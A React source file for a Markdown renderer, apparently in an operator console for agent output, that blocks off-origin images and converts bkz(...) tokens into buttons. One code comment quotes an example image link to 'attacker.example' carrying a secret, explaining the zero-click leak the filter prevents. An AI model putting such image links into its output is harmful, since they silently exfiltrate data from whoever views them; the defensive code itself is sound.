"use client";

import { type ComponentPropsWithoutRef, createContext, useContext } from "react";

import { ImageOff } from "lucide-react";
import ReactMarkdown, { type Components, type ExtraProps } from "react-markdown";
import remarkGfm from "remark-gfm";

import { httpHref } from "@/lib/http-href";

const PreContext = createContext(false);

function MarkdownPre({ node, children, ...p }: ComponentPropsWithoutRef<"pre"> & ExtraProps) {
  return (
    <PreContext.Provider value={true}>
      <pre className="my-1.5 overflow-auto rounded-md bg-muted/70 p-2.5 text-xs leading-relaxed" {...p}>
        {children}
      </pre>
    </PreContext.Provider>
  );
}

function MarkdownCode({ node, className, children, ...rest }: ComponentPropsWithoutRef<"code"> & ExtraProps) {
  const inPre = useContext(PreContext);
  const block = inPre || /language-/.test(className || "");
  return block ? (
    <code className={className ? `block font-mono text-xs ${className}` : "block font-mono text-xs"} {...rest}>
      {children}
    </code>
  ) : (
    <code className="break-all rounded bg-muted px-1 py-0.5 font-mono text-[0.85em]" {...rest}>
      {children}
    </code>
  );
}

// Images in agent and target text are fetched by the operator's browser as soon as
// they render, so ![x](https://attacker.example/?d=secret) would leak data without
// a click. Only same-origin images under /api/ and /uploads/ load.
const IMAGE_PATH = /^\/(?:api|uploads)\//;

// sameOriginImageSrc returns the same-origin path to load for an image source, or
// undefined when the image must not load. The returned value is the normalized path
// (dot segments resolved), so what is checked is what the browser fetches.
export function sameOriginImageSrc(src: string | undefined, origin: string | undefined): string | undefined {
  if (!src || src.includes("\\")) {
    return undefined;
  }
  const base = origin ?? "http://origin.invalid";
  let url: URL;
  try {
    url = new URL(src, base);
  } catch {
    return undefined;
  }
  if (
    url.origin !== new URL(base).origin ||
    url.username !== "" ||
    url.password !== "" ||
    !IMAGE_PATH.test(url.pathname) ||
    /%(?:2f|5c)/i.test(url.pathname)
  ) {
    return undefined;
  }
  return url.pathname + url.search + url.hash;
}

// Tailwind-styled element overrides (no typography plugin in this project, so we
// style each element). `node` is stripped — it's not a valid DOM attribute.
const components: Components = {
  h1: ({ node, ...p }) => <div className="mt-2.5 text-base font-semibold" {...p} />,
  h2: ({ node, ...p }) => <div className="mt-2 text-sm font-semibold" {...p} />,
  h3: ({ node, ...p }) => <div className="mt-1.5 text-sm font-medium text-foreground/90" {...p} />,
  h4: ({ node, ...p }) => <div className="mt-1.5 text-sm font-medium text-foreground/90" {...p} />,
  p: ({ node, ...p }) => <p className="leading-relaxed" {...p} />,
  ul: ({ node, ...p }) => <ul className="my-1 list-disc space-y-0.5 pl-5" {...p} />,
  ol: ({ node, ...p }) => <ol className="my-1 list-decimal space-y-0.5 pl-5" {...p} />,
  strong: ({ node, ...p }) => <strong className="font-semibold" {...p} />,
  a: ({ node, ...p }) => (
    <a className="text-primary underline underline-offset-2" target="_blank" rel="noreferrer" {...p} />
  ),
  img: ({ node, src, alt, ...p }) => {
    const raw = typeof src === "string" ? src : undefined;
    const safe = sameOriginImageSrc(raw, typeof window === "undefined" ? undefined : window.location.origin);
    if (safe) {
      // biome-ignore lint/performance/noImgElement: same-origin API content, not a static asset next/image could optimize.
      return <img {...p} src={safe} alt={alt} className="my-1 max-w-full" />;
    }
    // Not loaded: show the alt text and the URL so the operator can choose to open it.
    const href = httpHref(raw);
    const label = (
      <>
        <ImageOff className="mr-1 inline size-3.5 align-text-bottom" aria-hidden="true" />
        {alt}
        {alt && raw ? " " : null}
        {raw ? <span className="break-all font-mono text-xs">{raw}</span> : null}
      </>
    );
    return href ? (
      <a className="text-primary underline underline-offset-2" href={href} target="_blank" rel="noreferrer">
        {label}
      </a>
    ) : (
      <span className="text-muted-foreground">{label}</span>
    );
  },
  hr: () => <hr className="my-2 border-border" />,
  blockquote: ({ node, ...p }) => (
    <blockquote className="my-1 border-l-2 border-border pl-2.5 text-muted-foreground" {...p} />
  ),
  pre: MarkdownPre,
  code: MarkdownCode,
  table: ({ node, ...p }) => (
    <div className="my-1.5 overflow-x-auto">
      <table className="w-full border-collapse text-xs" {...p} />
    </div>
  ),
  th: ({ node, ...p }) => <th className="border border-border bg-muted/60 px-2 py-1 text-left font-medium" {...p} />,
  td: ({ node, ...p }) => <td className="border border-border px-2 py-1 align-top" {...p} />,
};

const RE_HTML_HEADING = /^<h([1-6])\s+[^>]*id=["'][^"']+["'][^>]*>(.*?)<\/h[1-6]>\s*$/i;
const RE_BRACE_ID = /\s*\{#[A-Za-z0-9._:-]+\}\s*$/;
const RE_BKZ_INLINE = /bkz\(([^)\r\n]+)\)/g;

function preprocessBkzMarkdown(text: string): string {
  const lines = text.split("\n");
  let inFence = false;
  return lines
    .map((line) => {
      const trimmed = line.trim();
      if (trimmed.startsWith("```")) {
        inFence = !inFence;
        return line;
      }
      if (inFence) return line;

      const htmlMatch = RE_HTML_HEADING.exec(trimmed);
      if (htmlMatch) {
        const level = Number(htmlMatch[1]);
        const title = htmlMatch[2].replace(/<[^>]+>/g, "").trim();
        return `${"#".repeat(Math.min(Math.max(level, 1), 6))} ${title}`;
      }

      let processed = line;
      if (/^#{1,6}\s+/.test(trimmed)) {
        processed = processed.replace(RE_BRACE_ID, "");
      }

      // Convert bkz(...) tokens outside inline code spans into #bkz: links.
      return processed
        .split(/(`[^`]*`)/g)
        .map((seg, idx) => {
          if (idx % 2 === 1) return seg;
          return seg.replace(RE_BKZ_INLINE, (full, inner: string) => {
            const target = inner.trim();
            if (!target) return full;
            return `[bkz(${target})](#bkz:${encodeURIComponent(target)})`;
          });
        })
        .join("");
    })
    .join("\n");
}

export function Markdown({ text, onBkzClick }: { text: string; onBkzClick?: (ref: string) => void }) {
  if (!onBkzClick) {
    return (
      <div className="min-w-0 space-y-1.5 text-sm [&>*:first-child]:mt-0">
        <ReactMarkdown remarkPlugins={[remarkGfm]} components={components}>
          {text}
        </ReactMarkdown>
      </div>
    );
  }
  const rendered = preprocessBkzMarkdown(text);
  const bkzComponents: Components = {
    ...components,
    a: ({ node, href, children, ...p }) => {
      if (typeof href === "string" && href.startsWith("#bkz:")) {
        const ref = decodeURIComponent(href.slice(5));
        return (
          <button
            type="button"
            onClick={() => onBkzClick(ref)}
            className="mx-0.5 inline-flex cursor-pointer items-center rounded border border-primary/30 bg-primary/10 px-1.5 py-0.5 font-mono text-xs font-medium text-primary transition-colors hover:bg-primary/20"
          >
            {children}
          </button>
        );
      }
      return (
        <a className="text-primary underline underline-offset-2" href={href} target="_blank" rel="noreferrer" {...p}>
          {children}
        </a>
      );
    },
  };
  return (
    <div className="min-w-0 space-y-1.5 text-sm [&>*:first-child]:mt-0">
      <ReactMarkdown remarkPlugins={[remarkGfm]} components={bkzComponents}>
        {rendered}
      </ReactMarkdown>
    </div>
  );
}
